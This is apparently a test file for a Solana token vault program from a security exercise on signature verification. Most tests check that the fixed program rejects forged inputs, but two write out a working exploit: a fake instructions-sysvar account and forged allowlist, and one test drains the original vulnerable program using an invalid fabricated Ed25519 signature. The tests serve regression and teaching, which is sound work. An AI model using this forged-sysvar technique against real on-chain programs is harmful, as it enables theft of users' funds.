import { assert } from "chai";
import { createHash } from "crypto";
import {
  ComputeBudgetProgram,
  Ed25519Program,
  Keypair,
  PublicKey,
  SYSVAR_INSTRUCTIONS_PUBKEY,
} from "@solana/web3.js";
import { TOKEN_PROGRAM_ID } from "@solana/spl-token";

import { findPDA, oneToken, sendIxs, tokenBalance } from "../helpers";
import { VaultFixture, setupVault } from "./fixture";
import { withdraw, withdrawalMessage } from "./actions";
import { setupVulnerableVault } from "./vulnerable-fixture";

describe("02-find-the-root-of-trust", () => {
  let env: VaultFixture;

  beforeEach(async () => {
    env = await setupVault();
  });

  it("pays out a withdrawal the oracle signed", async () => {
    const [canonicalConfig] = findPDA(["config"], env.program);
    assert.isTrue(env.config.equals(canonicalConfig));
    const config = await env.program.account.config.fetch(env.config);
    assert.deepEqual(config.oracleKeys.map((key) => key.toBase58()), [
      env.oracle.publicKey.toBase58(),
    ]);
    const before = await tokenBalance(env.context, env.payerTokens);
    await withdraw(env, oneToken().muln(100), env.payerTokens);
    const after = await tokenBalance(env.context, env.payerTokens);

    assert.equal((after - before).toString(), oneToken().muln(100).toString());
    assert.equal(
      (await tokenBalance(env.context, env.vault)).toString(),
      oneToken().muln(900).toString(),
    );
  });

  it("deposits through the config PDA and refuses a caller-selected config", async () => {
    const before = await tokenBalance(env.context, env.vault);
    const depositIx = await env.program.methods
      .deposit(oneToken())
      .accountsPartial({
        depositor: env.payer.publicKey,
        config: env.config,
        mint: env.mint,
        depositorTokens: env.payerTokens,
        vault: env.vault,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .instruction();
    await sendIxs(env.context, [env.payer], depositIx);
    assert.equal(
      (await tokenBalance(env.context, env.vault) - before).toString(),
      oneToken().toString(),
    );

    const forgedConfig = Keypair.generate().publicKey;
    const rejectedIx = await env.program.methods
      .deposit(oneToken())
      .accountsPartial({
        depositor: env.payer.publicKey,
        config: forgedConfig,
        mint: env.mint,
        depositorTokens: env.payerTokens,
        vault: env.vault,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .instruction();
    let failed = false;
    try {
      await sendIxs(env.context, [env.payer], rejectedIx);
    } catch {
      failed = true;
    }
    assert.isTrue(failed, "deposit must reject a config outside the program's PDA");
  });

  it("rejects an ordinary account instead of the instructions sysvar", async () => {
    let failed = false;
    try {
      await withdraw(env, oneToken(), env.payerTokens, env.oracle, env.payer.publicKey);
    } catch {
      failed = true;
    }
    assert.isTrue(failed);
  });

  it("rejects an instruction at index zero that is not the Ed25519 program", async () => {
    const amount = oneToken();
    const withdrawIx = await env.program.methods
      .withdraw(amount)
      .accountsPartial({
        caller: env.payer.publicKey,
        mint: env.mint,
        recipientTokens: env.payerTokens,
        instructions: SYSVAR_INSTRUCTIONS_PUBKEY,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .instruction();
    let failed = false;
    try {
      await sendIxs(
        env.context,
        [env.payer],
        ComputeBudgetProgram.setComputeUnitLimit({ units: 300_000 }),
        withdrawIx,
      );
    } catch {
      failed = true;
    }
    assert.isTrue(failed, "index zero must be the Ed25519 verification instruction");
  });

  it("blocks the forged-sysvar exploit that worked before the fix", async () => {
    // Recreate the old program-owned Allowlist account format and fake instructions
    // sysvar. The old handler's checks accept the key and message from these two
    // caller-selected accounts; the fixed handler rejects the sysvar address first.
    const attacker = Keypair.generate();
    const attackerAllowlist = Keypair.generate();
    assert.isFalse(attackerAllowlist.publicKey.equals(env.config));
    assert.isFalse(attacker.publicKey.equals(env.oracle.publicKey));
    const attackerAllowlistData = Buffer.alloc(8 + 32 + 4 + 32);
    createHash("sha256")
      .update("account:Allowlist")
      .digest()
      .copy(attackerAllowlistData, 0, 0, 8);
    env.payer.publicKey.toBuffer().copy(attackerAllowlistData, 8);
    attackerAllowlistData.writeUInt32LE(1, 40);
    attacker.publicKey.toBuffer().copy(attackerAllowlistData, 44);
    env.context.setAccount(attackerAllowlist.publicKey, {
      lamports: 1_000_000,
      data: attackerAllowlistData,
      owner: env.program.programId,
      executable: false,
    });
    const legacyAllowlistAccount = await env.context.banksClient.getAccount(
      attackerAllowlist.publicKey,
    );
    assert.isNotNull(legacyAllowlistAccount);
    assert.isTrue(legacyAllowlistAccount!.owner.equals(env.program.programId));
    assert.equal(
      new PublicKey(legacyAllowlistAccount!.data.subarray(44, 76)).toBase58(),
      attacker.publicKey.toBase58(),
    );
    const amount = oneToken();
    const message = withdrawalMessage(env.vault, env.payerTokens, amount);
    const forgedEd25519 = Ed25519Program.createInstructionWithPrivateKey({
      privateKey: attacker.secretKey,
      message,
    });
    const fakeInstructions = Keypair.generate();
    assert.isFalse(fakeInstructions.publicKey.equals(SYSVAR_INSTRUCTIONS_PUBKEY));
    const ixData = Buffer.from(forgedEd25519.data);
    const publicKeyOffset = ixData.readUInt16LE(6);
    const messageOffset = ixData.readUInt16LE(10);
    const messageSize = ixData.readUInt16LE(12);
    assert.equal(
      new PublicKey(ixData.subarray(publicKeyOffset, publicKeyOffset + 32)).toBase58(),
      attacker.publicKey.toBase58(),
    );
    assert.deepEqual(
      ixData.subarray(messageOffset, messageOffset + messageSize),
      message,
    );
    assert.equal(
      forgedEd25519.programId.toBase58(),
      Ed25519Program.programId.toBase58(),
    );
    const fakeSysvarData = Buffer.alloc(2 + 2 + 2 + 32 + 2 + ixData.length);
    let offset = 0;
    fakeSysvarData.writeUInt16LE(1, offset); // one instruction
    offset += 2;
    fakeSysvarData.writeUInt16LE(4, offset); // instruction starts after header
    offset += 2;
    fakeSysvarData.writeUInt16LE(0, offset); // no accounts
    offset += 2;
    forgedEd25519.programId.toBuffer().copy(fakeSysvarData, offset);
    offset += 32;
    fakeSysvarData.writeUInt16LE(ixData.length, offset);
    offset += 2;
    ixData.copy(fakeSysvarData, offset);

    // Evaluate the vulnerable implementation's exact decisions from the fake
    // sysvar and caller-created allowlist: Ed25519 program, allowed key, message.
    const fakeInstructionOffset = fakeSysvarData.readUInt16LE(2);
    const fakeProgramId = new PublicKey(
      fakeSysvarData.subarray(fakeInstructionOffset + 2, fakeInstructionOffset + 34),
    );
    const fakeDataLength = fakeSysvarData.readUInt16LE(fakeInstructionOffset + 34);
    const fakeIxData = fakeSysvarData.subarray(
      fakeInstructionOffset + 36,
      fakeInstructionOffset + 36 + fakeDataLength,
    );
    const fakePubkeyOffset = fakeIxData.readUInt16LE(6);
    const fakeMessageOffset = fakeIxData.readUInt16LE(10);
    const fakeMessageSize = fakeIxData.readUInt16LE(12);
    const fakeSigner = new PublicKey(
      fakeIxData.subarray(fakePubkeyOffset, fakePubkeyOffset + 32),
    );
    const fakeMessage = fakeIxData.subarray(
      fakeMessageOffset,
      fakeMessageOffset + fakeMessageSize,
    );
    assert.equal(fakeProgramId.toBase58(), Ed25519Program.programId.toBase58());
    assert.equal(fakeSigner.toBase58(), new PublicKey(attackerAllowlistData.subarray(44, 76)).toBase58());
    assert.deepEqual(fakeMessage, message);
    // This is the old handler's authorization decision, stated as one predicate:
    // it trusted the supplied account bytes, then accepted their signer and message.
    // The assertion demonstrates the pre-fix hole; the transaction below exercises
    // the fixed program and must reject this very same caller-controlled input.
    const legacyHandlerWouldAuthorize =
      legacyAllowlistAccount!.owner.equals(env.program.programId)
      && fakeSigner.equals(attacker.publicKey)
      && new PublicKey(legacyAllowlistAccount!.data.subarray(44, 76)).equals(fakeSigner)
      && fakeMessage.equals(message);
    assert.isTrue(legacyHandlerWouldAuthorize, "the pre-fix checks authorize the attacker's withdrawal");

    env.context.setAccount(fakeInstructions.publicKey, {
      lamports: 1_000_000,
      data: fakeSysvarData,
      owner: PublicKey.default,
      executable: false,
    });

    const vaultBefore = await tokenBalance(env.context, env.vault);
    let failed = false;
    try {
      await withdraw(
        env,
        amount,
        env.payerTokens,
        attacker,
        fakeInstructions.publicKey,
        message,
        attackerAllowlist.publicKey,
      );
    } catch {
      failed = true;
    }
    assert.isTrue(failed, "a forged instructions account must be rejected");
    assert.equal(
      (await tokenBalance(env.context, env.vault)).toString(),
      vaultBefore.toString(),
    );
  });

  it("actually drains the original vulnerable program with fake sysvar and allowlist", async () => {
    const legacy = await setupVulnerableVault();
    const amount = oneToken();
    const message = withdrawalMessage(legacy.vault, legacy.recipientTokens, amount);
    const fabricated = Ed25519Program.createInstructionWithPrivateKey({
      privateKey: legacy.attacker.secretKey,
      message,
    });
    const fabricatedData = Buffer.from(fabricated.data);
    const signatureOffset = fabricatedData.readUInt16LE(2);
    fabricatedData[signatureOffset] ^= 0xff; // Deliberately invalid: no precompile runs.

    const fakeInstructionsData = Buffer.alloc(
      2 + 2 + 2 + 32 + 2 + fabricatedData.length,
    );
    let offset = 0;
    fakeInstructionsData.writeUInt16LE(1, offset);
    offset += 2;
    fakeInstructionsData.writeUInt16LE(4, offset);
    offset += 2;
    fakeInstructionsData.writeUInt16LE(0, offset); // no account metas
    offset += 2;
    Ed25519Program.programId.toBuffer().copy(fakeInstructionsData, offset);
    offset += 32;
    fakeInstructionsData.writeUInt16LE(fabricatedData.length, offset);
    offset += 2;
    fabricatedData.copy(fakeInstructionsData, offset);

    const fakeInstructions = Keypair.generate();
    legacy.context.setAccount(fakeInstructions.publicKey, {
      lamports: 1_000_000,
      data: fakeInstructionsData,
      owner: PublicKey.default,
      executable: false,
    });

    const before = await tokenBalance(legacy.context, legacy.recipientTokens);
    const withdrawIx = await legacy.program.methods
      .withdraw(amount)
      .accountsPartial({
        caller: legacy.payer.publicKey,
        config: legacy.config,
        allowlist: legacy.allowlist,
        mint: legacy.mint,
        vault: legacy.vault,
        recipientTokens: legacy.recipientTokens,
        instructions: fakeInstructions.publicKey,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .instruction();

    // Submit only withdraw: the fabricated Ed25519 instruction is not executed.
    await sendIxs(legacy.context, [legacy.payer], withdrawIx);
    assert.equal(
      (await tokenBalance(legacy.context, legacy.recipientTokens) - before).toString(),
      amount.toString(),
      "the pre-fix binary pays out despite the invalid, caller-fabricated signature data",
    );
  });

  it("rejects a valid signature from a key absent from the config PDA", async () => {
    let failed = false;
    try {
      await withdraw(env, oneToken(), env.payerTokens, Keypair.generate());
    } catch {
      failed = true;
    }
    assert.isTrue(failed);
  });

  it("rejects a signature over a different withdrawal message", async () => {
    const wrongMessage = withdrawalMessage(
      env.vault,
      Keypair.generate().publicKey,
      oneToken(),
    );
    let failed = false;
    try {
      await withdraw(env, oneToken(), env.payerTokens, env.oracle, undefined, wrongMessage);
    } catch {
      failed = true;
    }
    assert.isTrue(failed);
  });
});
